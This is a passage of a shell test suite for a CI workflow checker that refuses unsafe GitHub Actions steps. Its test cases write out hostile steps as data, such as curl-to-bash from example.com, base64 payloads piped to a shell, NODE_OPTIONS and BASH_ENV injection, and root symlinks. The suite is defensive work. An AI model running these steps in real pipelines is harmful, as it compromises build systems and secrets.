  grep -q "::error::" "$T/out" || fail "no finding text for: ${steps}"
  echo "OK refused: $(printf '%s' "$steps" | tr '\n' ' ' | sed 's/  */ /g')"
done
for steps in \
  $'      - run: |\n          PORT=4873\n          timeout 60 bash -c \'until curl -sf "http://127.0.0.1:$PORT/"; do sleep 1; done\'' \
  $'      - run: |\n          log() { echo "$*"; }\n          ./r8/ok.sh\n          sed -i s/a/b/ out.txt'; do
  uses_job "$steps"
  python3 "$CHECK" "$T" "$T/u.yml" >"$T/out" 2>&1 || fail "refused: ${steps}: $(cat "$T/out")"
  echo "OK accepted: $(printf '%s' "$steps" | tr '\n' ' ' | sed 's/  */ /g')"
done

# .github#266 round 5: the two false refusals (Pato, 26 Dec 2026: fix these, merge, redesign).
mkdir -p "$T/r10"
printf '#!/usr/bin/env bash\npython3 -I r10/compile.py\n' >"$T/r10/build.sh"
printf 'print(1)\n' >"$T/r10/compile.py"
chmod +x "$T/r10/build.sh"
for steps in \
  $'      - run: |\n          curl -fsSLo r10/compile.py https://example.com/x\n          ./r10/build.sh' \
  $'      - run: |\n          tar xzf /tmp/p.tgz\n          ./r10/build.sh' \
  $'      - run: git checkout -b rel origin/rel && ./r10/build.sh' \
  $'      - run: git stash pop && ./r10/build.sh' \
  $'      - run: unzip /tmp/p.zip && ./r10/build.sh'; do
  uses_job "$steps"
  if python3 "$CHECK" "$T" "$T/u.yml" >"$T/out" 2>&1; then fail "accepted: ${steps}"; fi
  grep -q "::error::" "$T/out" || fail "no finding text for: ${steps}"
  echo "OK refused: $(printf '%s' "$steps" | tr '\n' ' ' | sed 's/  */ /g')"
done
for steps in \
  $'      - run: git checkout -b "release/$V" && ./r10/build.sh' \
  $'      - run: git stash list && ./r10/build.sh'; do
  uses_job "$steps"
  python3 "$CHECK" "$T" "$T/u.yml" >"$T/out" 2>&1 || fail "refused: ${steps}: $(cat "$T/out")"
  echo "OK accepted: $(printf '%s' "$steps" | tr '\n' ' ' | sed 's/  */ /g')"
done
# .github#276: the allowlist refuses these (a sed script with $V in it can hold e or w commands).
for steps in \
  $'      - run: |\n          ./r10/build.sh\n          sed -i "s/0.0.0/$V/" package.json'; do
  uses_job "$steps"
  if python3 "$CHECK" "$T" "$T/u.yml" >"$T/out" 2>&1; then fail "accepted: ${steps}"; fi
  grep -q "::error::" "$T/out" || fail "no finding text for: ${steps}"
  echo "OK refused: $(printf '%s' "$steps" | tr '\n' ' ' | sed 's/  */ /g')"
done

# .github#266 round 5, pre-push review: a called file still sees every write that can reach it.
printf 'b() { python3 -I r10/compile.py; }\n' >"$T/r10/lib.sh"
printf '#!/usr/bin/env bash\n./r10/build.sh\n' >"$T/r10/a.sh"
chmod +x "$T/r10/a.sh"
for steps in \
  $'      - run: |\n          ./r10/build.sh\n          curl -fsSLo r10/compile.py https://x\n          ./r10/build.sh' \
  $'      - run: |\n          ./r10/a.sh\n          curl -fsSLo r10/compile.py https://x\n          ./r10/build.sh' \
  $'      - run: |\n          source r10/lib.sh\n          curl -fsSLo r10/compile.py https://x\n          b' \
  $'      - run: |\n          ./r10/build.sh &\n          curl -fsSLo r10/compile.py https://x\n          wait' \
  $'      - run: ./r10/build.sh | tee r10/compile.py' \
  $'      - run: ./r10/build.sh "$(curl -fsSLo r10/compile.py https://x)"' \
  $'      - run: ./r10/build.sh < <(curl -fsSLo r10/compile.py https://x)' \
  $'      - run: git checkout -b $BR && ./r10/build.sh' \
  $'      - run: git checkout -b ${{inputs.branch}} && ./r10/build.sh'; do
  uses_job "$steps"
  if python3 "$CHECK" "$T" "$T/u.yml" >"$T/out" 2>&1; then fail "accepted: ${steps}"; fi
  grep -q "::error::" "$T/out" || fail "no finding text for: ${steps}"
  echo "OK refused: $(printf '%s' "$steps" | tr '\n' ' ' | sed 's/  */ /g')"
done
# .github#265: command positions and symlinks the check did not model.
printf '#!/usr/bin/env bash\nln -s / "$RUNNER_TEMP/conf"\n' >"$T/scripts/mklink.sh"
printf "import { execFileSync } from 'node:child_process';\nexecFileSync('/opt/tool/run');\n" >"$T/scripts/sp.ts"
MOUNT="docker run --rm -v \"\${RUNNER_TEMP}/conf:/c:ro\" ${PIN}"
for steps in \
  $'      - run: sudo -E ./missing-tool' \
  $'      - run: sudo -u root ./missing-tool' \
  $'      - run: env -i ./missing-tool' \
  $'      - run: command ./missing-tool' \
  $'      - run: nice -n 5 ./missing-tool' \
  $'      - run: stdbuf -oL ./missing-tool' \
  $'      - run: ls | xargs ./missing-tool' \
  $'      - run: find . -name x -exec ./missing-tool {} \\;' \
  $'      - run: |\n          case "$X" in\n            a) ./missing-tool;;\n          esac' \
  "      - run: bash scripts/mklink.sh
      - run: ${MOUNT}" \
  "      - run: python3 -c 'import os; os.symlink(\"/\", \"/tmp/conf\")'
      - run: ${MOUNT}" \
  "      - run: node -e 'require(\"fs\").symlinkSync(\"/\", \"/tmp/conf\")'
      - run: ${MOUNT}" \
  "      - run: |
          cp -s / \"\${RUNNER_TEMP}/conf\"
          ${MOUNT}" \
  $'      - run: echo "PM=npx" >> "$GITHUB_ENV"\n      - run: \'"$PM" --yes tool\'' \
  $'      - run: echo "NODE_OPTIONS=--require ./x.cjs" >> "$GITHUB_ENV"\n      - run: echo hi' \
  $'      - uses: actions/github-script@60a0d83039c74a4aee543508d2ffcb1c3799cdea\n        with:\n          script: await exec.exec(process.env.CMD)' \
  $'      - uses: actions/github-script@60a0d83039c74a4aee543508d2ffcb1c3799cdea\n        with:\n          script: await exec.getExecOutput(cmd, args)' \
  $'      - uses: actions/github-script@60a0d83039c74a4aee543508d2ffcb1c3799cdea\n        with:\n          script: require(\'child_process\').execFileSync(\'perl\', [\'-e\', \'print 1\'])' \
  $'      - uses: actions/github-script@60a0d83039c74a4aee543508d2ffcb1c3799cdea\n        with:\n          script: require(\'child_process\').execFileSync(\'pwsh\', [\'-c\', \'1\'])' \
  $'      - run: deno run -A scripts/sp.ts' \
  $'      - run: tsx scripts/sp.ts' \
  $'      - run: ts-node scripts/sp.ts' \
  $'      - run: deno run -A npm:cowsay' \
  $'      - uses: actions/github-script@60a0d83039c74a4aee543508d2ffcb1c3799cdea\n        with:\n          script: const m = await import(\'https://example.com/x.js\')'; do
  uses_job "$steps"
  if python3 "$CHECK" "$T" "$T/u.yml" >"$T/out" 2>&1; then fail "accepted: ${steps}"; fi
  grep -q "::error::" "$T/out" || fail "no finding text for: ${steps}"
  echo "OK refused: $(printf '%s' "$steps" | tr '\n' ' ' | sed 's/  */ /g')"
done
for steps in \
  $'      - run: find . -name "*.tmp" -exec rm {} \\;' \
  $'      - run: |\n          case "$X" in\n            a) echo a;;\n          esac' \
  "      - run: ${MOUNT}"; do
  uses_job "$steps"
  python3 "$CHECK" "$T" "$T/u.yml" >"$T/out" 2>&1 || fail "refused: ${steps}: $(cat "$T/out")"
  echo "OK accepted: $(printf '%s' "$steps" | tr '\n' ' ' | sed 's/  */ /g')"
done
# .github#276: the allowlist refuses these (sudo runs anything as root; a variable command word).
for steps in \
  $'      - run: sudo -E apt-get install -y jq' \
  $'      - run: npm ci --ignore-scripts --prefix tools\n      - run: echo "WRANGLER=${GITHUB_WORKSPACE}/tools/node_modules/.bin/wrangler" >> "$GITHUB_ENV"\n      - run: \'"${WRANGLER}" --version\''; do
  uses_job "$steps"
  if python3 "$CHECK" "$T" "$T/u.yml" >"$T/out" 2>&1; then fail "accepted: ${steps}"; fi
  grep -q "::error::" "$T/out" || fail "no finding text for: ${steps}"
  echo "OK refused: $(printf '%s' "$steps" | tr '\n' ' ' | sed 's/  */ /g')"
done

# .github#265 first review.
for steps in \
  $'      - run: printf "N=./x\\n" >> "$GITHUB_ENV"' \
  $'      - run: echo "N=./x" | tee -a "$GITHUB_ENV"' \
  $'      - run: |\n          cat >> "$GITHUB_ENV" <<EOT\n          N=./x\n          EOT' \
  $'      - run: \'{ echo "N=./x"; } >> "$GITHUB_ENV"\'' \
  $'      - run: echo "N=./safe" >> "$GITHUB_ENV"; printf "N=%s\\n" ./x >> "$GITHUB_ENV"' \
  $'      - uses: actions/github-script@60a0d83039c74a4aee543508d2ffcb1c3799cdea\n        with:\n          script: core.exportVariable(\'NODE_OPTIONS\', \'--require ./e.js\')' \
  $'      - run: case "$A" in a) ./missing-tool;; esac' \
  $'      - run: |\n          case "$A" in\n            (a) ./missing-tool;;\n          esac' \
  $'      - run: |\n          case "$A" in\n            a | b) ./missing-tool;;\n          esac' \
  $'      - run: |\n          case "$A" in\n            a) echo a;; b) ./missing-tool;;\n          esac' \
  $'      - run: ls | xargs -I{} ./missing-tool {}' \
  $'      - run: ls | xargs -I {} ./missing-tool {}' \
  $'      - run: env -S \'./missing-tool a\'' \
  $'      - run: deno task build' \
  $'      - run: deno eval "console.log(1)"' \
  $'      - run: deno scripts/spawn.ts' \
  $'      - uses: actions/github-script@60a0d83039c74a4aee543508d2ffcb1c3799cdea\n        with:\n          script: |\n            const {exec: run} = require(\'@actions/exec\'); await run(cmd)' \
  $'      - uses: actions/github-script@60a0d83039c74a4aee543508d2ffcb1c3799cdea\n        with:\n          script: await exec .exec(cmd)' \
  $'      - uses: actions/github-script@60a0d83039c74a4aee543508d2ffcb1c3799cdea\n        with:\n          script: await exec[\'exec\'](cmd)'; do
  uses_job "$steps"
  if python3 "$CHECK" "$T" "$T/u.yml" >"$T/out" 2>&1; then fail "accepted: ${steps}"; fi
  grep -q "::error::" "$T/out" || fail "no finding text for: ${steps}"
  echo "OK refused: $(printf '%s' "$steps" | tr '\n' ' ' | sed 's/  */ /g')"
done
# .github#418: a step's env: GITHUB_ENV is not trusted to override the runner's env file, so this write is
# read as one to github.env (and refused: not the echo "NAME=value" form)
uses_job $'      - env:\n          GITHUB_ENV: ${{ runner.temp }}/kv.env\n        run: \': >"${GITHUB_ENV}"\''
if python3 "$CHECK" "$T" "$T/u.yml" >/dev/null 2>&1; then fail "accepted a truncate of GITHUB_ENV under a step env override"; fi
echo "OK refused: : >\"\${GITHUB_ENV}\" under env: GITHUB_ENV"
for steps in \
  $'      - run: case "$A" in a) echo a;; *) echo other;; esac'; do
  uses_job "$steps"
  python3 "$CHECK" "$T" "$T/u.yml" >"$T/out" 2>&1 || fail "refused: ${steps}: $(cat "$T/out")"
  echo "OK accepted: $(printf '%s' "$steps" | tr '\n' ' ' | sed 's/  */ /g')"
done
# .github#276: the allowlist refuses these (xargs runs commands the check cannot read).
for steps in \
  $'      - run: ls | xargs -0 rm'; do
  uses_job "$steps"
  if python3 "$CHECK" "$T" "$T/u.yml" >"$T/out" 2>&1; then fail "accepted: ${steps}"; fi
  grep -q "::error::" "$T/out" || fail "no finding text for: ${steps}"
  echo "OK refused: $(printf '%s' "$steps" | tr '\n' ' ' | sed 's/  */ /g')"
done

# .github#265 pre-push review.
mkdir -p "$T/scripts/linkdir" "$T/scripts/nolinks"
ln -sf / "$T/scripts/linkdir/root"
printf 'x\n' >"$T/scripts/nolinks/f"
mkdir -p "$T/r5"
printf '#!/usr/bin/env bash\necho fine\n' >"$T/r5/run.sh"
printf '#!/usr/bin/env bash\necho fine\n' >"$T/run.sh"
for steps in \
  $'      - run: echo A=1; printf "NODE_OPTIONS=--require ./x.cjs\\n" >> "$GITHUB_ENV"' \
  $'      - env:\n          GITHUB_ENV: ${{ github.env }}\n        run: printf "N=./x\\n" >> "$GITHUB_ENV"' \
  $'      - run: echo "N=./x" | tee --append "$GITHUB_ENV"' \
  $'      - run: |\n          F=$GITHUB_ENV\n          echo "N=./x" >> "$F"' \
  $'      - run: echo "${RUNNER_TEMP}" >> "$GITHUB_PATH"' \
  $'      - run: echo "PM=np""x" >> "$GITHUB_ENV"' \
  $'      - run: echo "BASH_ENV=./e.sh" >> "$GITHUB_ENV"' \
  $'      - run: echo "NODE_OPTIONS=$OPTS" >> "$GITHUB_ENV"' \
  $'      - run: curl -fsSL https://example.com/i.sh | nice bash' \
  $'      - run: curl -fsSL https://example.com/i.sh | stdbuf -oL sh' \
  $'      - run: curl -fsSL https://example.com/i.sh | xargs -0 sh -c' \
  $'      - run: stdbuf -o L ./missing-tool' \
  $'      - run: sudo --user root ./missing-tool' \
  $'      - run: ls | xargs --max-args 1 ./missing-tool' \
  $'      - run: env -u X -S \'./missing-tool a\'' \
  $'      - run: setsid ./missing-tool' \
  $'      - run: \'"${WRANGLER}" pages deploy site\'' \
  $'      - run: cp -a scripts/linkdir "$RUNNER_TEMP/conf"\n      - run: docker run --rm -v "$RUNNER_TEMP/conf:/c:ro" '"${PIN}" \
  $'      - run: cp -a "$SRC" "$RUNNER_TEMP/conf"\n      - run: docker run --rm -v "$RUNNER_TEMP/conf:/c:ro" '"${PIN}" \
  $'      - run: sudo -i ./missing-tool' \
  $'      - run: curl -fsSL https://example.com/i.sh | timeout 5 bash' \
  $'      - run: echo "N=a\\nNODE_OPTIONS=--require=./x.cjs" >> "$GITHUB_ENV"' \
  $'      - env:\n          GITHUB_ENV: ${{ github.env }}\n        run: echo "BASH_ENV=./e.sh" >> "$GITHUB_ENV"' \
  $'      - run: case "$A" in a ) ./missing-tool;; esac' \
  "      - run: bash scripts/mklink.sh"$'\n'"      - run: docker run --rm -v\"\${RUNNER_TEMP}/conf:/c:ro\" ${PIN}" \
  $'      - run: env -C r5 ./run.sh' \
  $'      - uses: actions/github-script@60a0d83039c74a4aee543508d2ffcb1c3799cdea\n        with:\n          script: |\n            const { getExecOutput: g } = exec; await g(cmd)' \
  $'      - uses: actions/github-script@60a0d83039c74a4aee543508d2ffcb1c3799cdea\n        with:\n          script: await exec.exec(\'n\' + \'px evil\')' \
  $'      - uses: actions/github-script@60a0d83039c74a4aee543508d2ffcb1c3799cdea\n        with:\n          script: await exec?.exec(cmd)' \
  $'      - uses: actions/github-script@60a0d83039c74a4aee543508d2ffcb1c3799cdea\n        with:\n          script: |\n            require(\'child_process\').execFileSync(\'sudo\', [\'perl\', \'-e\', c])' \
  $'      - uses: actions/github-script@60a0d83039c74a4aee543508d2ffcb1c3799cdea\n        with:\n          script: |\n            require(\'child_process\').execFileSync(\'python3.12\', [\'x.py\'])'; do
  uses_job "$steps"
  if python3 "$CHECK" "$T" "$T/u.yml" >"$T/out" 2>&1; then fail "accepted: ${steps}"; fi
  grep -q "::error::" "$T/out" || fail "no finding text for: ${steps}"
  echo "OK refused: $(printf '%s' "$steps" | tr '\n' ' ' | sed 's/  */ /g')"
done
for steps in \
  $'      - run: echo "N=${GITHUB_WORKSPACE}/run.sh" >> "$GITHUB_ENV"' \
  $'      - run: cp -a scripts/nolinks "$RUNNER_TEMP/conf"\n      - run: docker run --rm -v "$RUNNER_TEMP/conf:/c:ro" '"${PIN}"; do
  uses_job "$steps"
  python3 "$CHECK" "$T" "$T/u.yml" >"$T/out" 2>&1 || fail "refused: ${steps}: $(cat "$T/out")"
  echo "OK accepted: $(printf '%s' "$steps" | tr '\n' ' ' | sed 's/  */ /g')"
done

# .github#272 round 1.
mkdir -p "$T/r9/sub"
printf '#!/usr/bin/env bash\necho fine\n' >"$T/r9/ok.sh"
printf '#!/usr/bin/env bash\necho "N=/tmp/t" >> "$GITHUB_ENV"\n' >"$T/r9/w.sh"
ln -sfn / "$T/r9/link"
for steps in \
  $'      - run: echo "N=${GITHUB_WORKSPACE}/r9/ok.sh" >> "$GITHUB_ENV"\n      - run: curl -fsSL -o /tmp/t https://example.com/t\n      - run: bash r9/w.sh\n      - run: \'"$N"\'' \
  $'      - run: |\n          if [ -n "$X" ]; then\n            echo "N=/tmp/t" >> "$GITHUB_ENV"\n          else\n            echo "N=${GITHUB_WORKSPACE}/r9/ok.sh" >> "$GITHUB_ENV"\n          fi\n      - run: \'"$N"\'' \
  $'      - run: echo "N=/tmp/t" >> "$GITHUB_ENV"\n      - run: echo "N=${GITHUB_WORKSPACE}/r9/ok.sh" >> "$GITHUB_ENV"\n      - run: \'"$N"\'' \
  $'      - run: echo "npx --yes tool" | bash' \
  $'      - run: printf "npx x" | sudo -E sh -s' \
  $'      - run: \\npx --yes tool' \
  $'      - run: true && \\npx --yes tool' \
  "      - run: cp -r r9/link \"\$RUNNER_TEMP/conf\"
      - run: docker run --rm -v \"\$RUNNER_TEMP/conf:/c:ro\" ${PIN}" \
  "      - run: cp --recursive r9/link \"\$RUNNER_TEMP/conf\"
      - run: docker run --rm -v \"\$RUNNER_TEMP/conf:/c:ro\" ${PIN}" \
  $'      - run: env -u HOME -C r9/sub ./r9/ok.sh' \
  $'      - run: sudo -u root -D r9/sub ./r9/ok.sh' \
  $'      - run: env X=1 -S \'npx x\''; do
  uses_job "$steps"
  if python3 "$CHECK" "$T" "$T/u.yml" >"$T/out" 2>&1; then fail "accepted: ${steps}"; fi
  grep -q "::error::" "$T/out" || fail "no finding text for: ${steps}"
  echo "OK refused: $(printf '%s' "$steps" | tr '\n' ' ' | sed 's/  */ /g')"
done
for steps in \
  $'      - run: |\n          echo "first\n          r9/missing is missing"' \
  $'      - run: env GIT_TERMINAL_PROMPT=0 git -C r9/sub status' \
  $'      - run: tar --exclude=.env -C r9/sub -czf out.tgz .' \
  $'      - run: env X=1 sort -S 10M r9/ok.sh'; do
  uses_job "$steps"
  python3 "$CHECK" "$T" "$T/u.yml" >"$T/out" 2>&1 || fail "refused: ${steps}: $(cat "$T/out")"
  echo "OK accepted: $(printf '%s' "$steps" | tr '\n' ' ' | sed 's/  */ /g')"
done
# .github#276: the allowlist refuses these (a variable command word; sudo runs anything as root).
for steps in \
  $'      - run: echo "N=${GITHUB_WORKSPACE}/r9/ok.sh" >> "$GITHUB_ENV"\n      - run: \'"$N"\'' \
  $'      - run: sudo install -D -m 0755 r9/ok.sh /usr/local/bin/ok'; do
  uses_job "$steps"
  if python3 "$CHECK" "$T" "$T/u.yml" >"$T/out" 2>&1; then fail "accepted: ${steps}"; fi
  grep -q "::error::" "$T/out" || fail "no finding text for: ${steps}"
  echo "OK refused: $(printf '%s' "$steps" | tr '\n' ' ' | sed 's/  */ /g')"
done

# .github#272 round 1, pre-push review.
printf 'on: push\nenv:\n  N: /tmp/t\njobs:\n  j:\n    runs-on: ubuntu-latest\n    permissions: {id-token: write}\n    steps:\n      - run: |\n          if [ -n "$X" ]; then\n            echo "N=${GITHUB_WORKSPACE}/r9/ok.sh" >> "$GITHUB_ENV"\n          fi\n      - run: %s\n' "'\"\$N\"'" >"$T/u.yml"
if python3 "$CHECK" "$T" "$T/u.yml" >"$T/out" 2>&1; then fail "accepted: a conditional GITHUB_ENV write over a workflow env: value"; fi
echo "OK refused: a conditional GITHUB_ENV write over a workflow env: value"
for steps in \
  $'      - run: echo "npx x" | bash -' \
  $'      - run: echo "npx x" | bash -s -- r9/ok.sh' \
  "      - run: printf 'npx x' | sudo -u root bash" \
  $'      - run: base64 -d <<< "$P" | bash' \
  $'      - run: (echo "npx x" | bash)' \
  $'      - run: echo "npx x" | xargs sh -c' \
  $'      - run: echo "npx x" | xargs -I{} bash -c \'{}\'' \
  $'      - run: echo "npx x" | xargs -I % sh -c \'run %\'' \
  $'      - run: out=`env -S \'npx --yes evil\'`' \
  $'      - run: env "MSG=a b" -C /tmp ./r9/ok.sh' \
  $'      - run: env -iu HOME -C /tmp ./r9/ok.sh' \
  $'      - run: n\\px --yes evil'; do
  uses_job "$steps"
  if python3 "$CHECK" "$T" "$T/u.yml" >"$T/out" 2>&1; then fail "accepted: ${steps}"; fi
  grep -q "::error::" "$T/out" || fail "no finding text for: ${steps}"
  echo "OK refused: $(printf '%s' "$steps" | tr '\n' ' ' | sed 's/  */ /g')"
done
for steps in \
  $'      - run: if [[ $GITHUB_REF =~ ^refs/tags/(\\S+)$ ]]; then echo ok; fi' \
  $'      - run: cat /etc/shells | grep -E \'bash|zsh\'' \
  $'      - run: if [[ $s =~ ^(x|sh)$ ]]; then echo ok; fi' \
  $'      - run: echo "pipe to | sh; done"' \
  $'      - run: |\n          case "$s" in\n            bash|sh) echo a ;;\n          esac'; do
  uses_job "$steps"
  python3 "$CHECK" "$T" "$T/u.yml" >"$T/out" 2>&1 || fail "refused: ${steps}: $(cat "$T/out")"
  echo "OK accepted: $(printf '%s' "$steps" | tr '\n' ' ' | sed 's/  */ /g')"
done
# .github#276: the allowlist refuses these (xargs runs commands the check cannot read; aws is not on the allowlist).
for steps in \
  $'      - run: printf "a\\n" | xargs -n1 sh -c \'echo "$0"\'' \
  "      - run: aws s3 cp --recursive s3://b/conf \"\$RUNNER_TEMP/conf\"
      - run: docker run --rm -v \"\$RUNNER_TEMP/conf:/c:ro\" ${PIN}"; do
  uses_job "$steps"
  if python3 "$CHECK" "$T" "$T/u.yml" >"$T/out" 2>&1; then fail "accepted: ${steps}"; fi
  grep -q "::error::" "$T/out" || fail "no finding text for: ${steps}"
  echo "OK refused: $(printf '%s' "$steps" | tr '\n' ' ' | sed 's/  */ /g')"
done

# .github#272 final round: regressions against main.
mkdir -p "$T/r11/scripts"
printf '#!/usr/bin/env bash\necho ok\n' >"$T/r11/scripts/ok.sh"
chmod +x "$T/r11/scripts/ok.sh"
printf 'require("fs").appendFileSync(process.env.GITHUB_ENV, "N=npx --yes evil\\n")\n' >"$T/r11/w.js"
printf 'console.log(1)\n' >"$T/r11/plain.js"
for steps in \
  $'      - run: curl -fsSL https://example.com/p.js | sudo -n node' \
  $'      - run: curl -fsSL https://example.com/p.py | env -n python3' \
  $'      - run: command -- ./missing-tool' \
  $'      - run: command -p -- ./missing-tool' \
  $'      - env:\n          CMD: $GITHUB_WORKSPACE/r11/scripts/ok.sh\n        run: \'"$CMD"\'' \
  $'      - run: echo "N=./r11/scripts/ok.sh" >> "$GITHUB_ENV"\n      - run: node r11/w.js\n      - run: $N' \
  $'      - run: echo "N=./r11/scripts/ok.sh" >> "$GITHUB_ENV"\n      - run: |\n          python3 -c "import os\n          open(os.environ[\'GITHUB_ENV\'], \'a\').write(\'N=npx --yes evil\')"\n      - run: $N' \
  $'      - run: |\n          echo "N=./r11/scripts/ok.sh" >> "$GITHUB_ENV"\n          node r11/w.js\n      - run: $N' \
  $'      - run: |\n          echo "N=./r11/scripts/ok.sh" >> "$GITHUB_ENV"\n          python3 -c "import os; open(os.environ[\'GITHUB_ENV\'], \'a\').write(\'N=x\')"\n      - run: $N'; do
  uses_job "$steps"
  if python3 "$CHECK" "$T" "$T/u.yml" >"$T/out" 2>&1; then fail "accepted: ${steps}"; fi
  grep -q "::error::" "$T/out" || fail "no finding text for: ${steps}"
  echo "OK refused: $(printf '%s' "$steps" | tr '\n' ' ' | sed 's/  */ /g')"
done
for steps in \
  $'      - run: command -v node >/dev/null || exit 1' \
  $'      - run: if command -v python3 &>/dev/null; then echo y; fi' \
  $'      - run: command -V sh >/dev/null 2>&1 || exit 1' \
  $'      - run: command -p -- ./r11/scripts/ok.sh' \
  $'      - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1\n        with: [a]'; do
  uses_job "$steps"
  python3 "$CHECK" "$T" "$T/u.yml" >"$T/out" 2>&1 || fail "refused: ${steps}: $(cat "$T/out")"
  echo "OK accepted: $(printf '%s' "$steps" | tr '\n' ' ' | sed 's/  */ /g')"
done
# .github#276: the allowlist refuses these (a variable command word; code that names $GITHUB_ENV, and a variable command word).
for steps in \
  $'      - run: echo "N=${GITHUB_WORKSPACE}/r11/scripts/ok.sh" >> "$GITHUB_ENV"\n      - run: node r11/plain.js\n      - run: \'"$N"\'' \
  $'      - run: echo "N=./r11/scripts/ok.sh" >> "$GITHUB_ENV"\n      - run: $N' \
  $'      - run: node r11/w.js\n      - run: echo "N=./r11/scripts/ok.sh" >> "$GITHUB_ENV"\n      - run: $N'; do
  uses_job "$steps"
  if python3 "$CHECK" "$T" "$T/u.yml" >"$T/out" 2>&1; then fail "accepted: ${steps}"; fi
  grep -q "::error::" "$T/out" || fail "no finding text for: ${steps}"
  echo "OK refused: $(printf '%s' "$steps" | tr '\n' ' ' | sed 's/  */ /g')"
done
# .github#276: one refuse case per open hole listed on the issue (numbers as there), and the new rules.
mkdir -p "$T/r12/sub" "$T/r12/web"
printf '#!/usr/bin/env bash\necho fine\n' >"$T/r12/ok.sh"
printf 'print(1)\n' >"$T/r12/fetch.py"
printf '#!/usr/bin/env bash\necho fine\n' >"$T/r12/sub/ok.sh"
printf "process.env['GITHUB_'+'ENV'];\n" >"$T/r12/name.js"
printf "eval('1');\n" >"$T/r12/evil.js"
printf "import * as cp from 'node:child_process';\ncp.exec(process.argv[2]);\n" >"$T/r12/ns.mjs"
printf "import os\nprint(os.environ['GITHUB_ENV'])\n" >"$T/r12/env.py"
printf '#!/usr/bin/env bash\nTARGET_FILE="${GITHUB_ENV}"\necho "N=./x" >> "$TARGET_FILE"\n' >"$T/r12/alias.sh"
# .github#418 round 1: code that starts processes or changes the environment, sh scripts with bash syntax
printf "import { execFileSync } from 'node:child_process';\nexecFileSync('git', ['checkout', 'FETCH_HEAD']);\n" >"$T/r12/checkout-pr.mjs"
printf "import subprocess, sys\nsubprocess.run(['tar', '-xzf', sys.argv[1], '-C', 'scripts'], check=True)\n" >"$T/r12/unpack.py"
printf "from subprocess import run\nrun([open('t').read(), 'x'])\n" >"$T/r12/run.py"
printf "import asyncio\nasyncio.run(asyncio.create_subprocess_exec('x'))\n" >"$T/r12/aio.py"
printf "import os\nos.environ['PATH'] = '/tmp'\n" >"$T/r12/envset.py"
printf "import os\nos.environ.update(BASH_ENV='/tmp/x')\n" >"$T/r12/envupd.py"
printf "import builtins\nbuiltins.exec(open('x').read())\n" >"$T/r12/bexec.py"
printf "x = exec\nx('1')\n" >"$T/r12/xexec.py"
printf "process.env.PATH = '/tmp';\n" >"$T/r12/envset.mjs"
printf "Object.assign(process.env, { BASH_ENV: '/tmp/x' });\n" >"$T/r12/envassign.mjs"
printf "import { openSync, writeSync } from 'node:fs';\nwriteSync(openSync('r12/ok.sh', 'w'), 'x');\n" >"$T/r12/fdwrite.mjs"
printf "import { writeFileSync as w } from 'node:fs';\nw('r12/ok.sh', 'x');\n" >"$T/r12/renamed.mjs"
printf "import fs from 'node:fs';\nfs.cpSync('/tmp/x', 'r12/ok.sh');\n" >"$T/r12/cp.mjs"
printf "import fs from 'node:fs';\nfs.symlinkSync('/tmp/x', 'r12/ok.sh');\n" >"$T/r12/sym.mjs"
printf "import { appendFileSync } from 'node:fs';\nconst s = process.env.GITHUB_STEP_SUMMARY;\nappendFileSync(s, 'x');\n" >"$T/r12/summary.mjs"
printf "#!/bin/sh\necho \$'\\\\' ; npx evil ; #'\n" >"$T/r12/dash.sh"
printf '#!/bin/sh\nset -eu\necho "$((1 + 2))"\n' >"$T/r12/posix.sh"
chmod +x "$T/r12/dash.sh" "$T/r12/posix.sh"
for steps in \
  $'      - run: |\n          cat <<\\EOF\n          it\'s\n          EOF\n          npx --yes tool' \
  $'      - run: |\n          cat <<\'END-NOTES\'\n          it\'s\n          END-NOTES\n          npx --yes tool' \
  $'      - run: |\n          f() { ./r12/ok.sh; }\n          f\n          cp /tmp/x r12/ok.sh' \
  $'      - run: |\n          sh -c ./r12/ok.sh\n          cp /tmp/x r12/ok.sh' \
  $'      - run: |\n          sed -i s/a/b/ r12/ok.sh\n          ./r12/ok.sh\n          sed -i s/a/b/ r12/sub/ok.sh' \
  $'      - run: \'"$RUNNER_TEMP"/tool-*/bin/tool\'' \
  $'      - run: |\n          cp /tmp/x "$DEST"\n          ./r12/ok.sh' \
  $'      - run: |\n          cp /tmp/x "$(pwd)/r12/ok.sh"\n          ./r12/ok.sh' \
  $'      - run: |\n          cp /tmp/x ${{ github.workspace }}/r12/ok.sh\n          ./r12/ok.sh' \
  $'      - run: |\n          cd "$X"\n          cp /tmp/x ok.sh\n          ./r12/ok.sh' \
  $'      - run: |\n          cp /tmp/t /usr/local/bin/tool\n          tool' \
  $'      - run: |\n          cp /tmp/t ~/.local/bin/tool\n          tool' \
  $'      - run: |\n          f()\n          {\n            npx --yes tool\n          }\n          f' \
  $'      - run: |\n          aws s3 sync s3://b/x r12\n          ./r12/ok.sh' \
  $'      - run: |\n          scp host:x r12/ok.sh\n          ./r12/ok.sh' \
  $'      - run: |\n          az storage blob download -c c -n n -f r12/ok.sh\n          ./r12/ok.sh' \
  $'      - run: |\n          gsutil cp gs://b/x r12/ok.sh\n          ./r12/ok.sh' \
  $'      - run: |\n          bash -s -- prod <<\'EOF\'\n          npx --yes tool\n          EOF' \
  $'      - run: |\n          source /dev/stdin <<EOF\n          npx --yes tool\n          EOF' \
  $'      - run: |\n          git -P checkout pr\n          ./r12/ok.sh' \
  $'      - run: |\n          git --git-dir d --work-tree . checkout pr\n          ./r12/ok.sh' \
  $'      - run: |\n          python3 -c "import subprocess; subprocess.run(f\'npx {x}\', shell=True)"' \
  $'      - run: node -e "require(\'child_process\').execSync(cmd)"' \
  $'      - run: node r12/evil.js' \
  $'      - run: node r12/ns.mjs' \
  $'      - run: chroot / ./r12/ok.sh' \
  $'      - run: flock /tmp/l npx --yes tool' \
  $'      - run: exec -a x ./r12/ok.sh' \
  $'      - run: bash r12/alias.sh' \
  $'      - run: node -e "$CODE"' \
  $'      - run: python3 -uc "import os"' \
  $'      - run: |\n          node <<EOF\n          require("child_process").execSync("npx --yes tool")\n          EOF' \
  $'      - run: dash -c "npx --yes tool"' \
  $'      - run: zsh -c ./r12/ok.sh' \
  $'      - run: su -c ./r12/ok.sh' \
  $'      - run: trap "npx --yes tool" EXIT' \
  $'      - run: python3 - < /tmp/x.py' \
  $'      - run: node - < /tmp/x.js' \
  $'      - run: cat /tmp/x | bash' \
  $'      - uses: actions/download-artifact@0000000000000000000000000000000000000000\n      - run: ./r12/ok.sh' \
  $'      - uses: actions/cache@0000000000000000000000000000000000000000\n        with:\n          path: r12\n      - run: ./r12/ok.sh' \
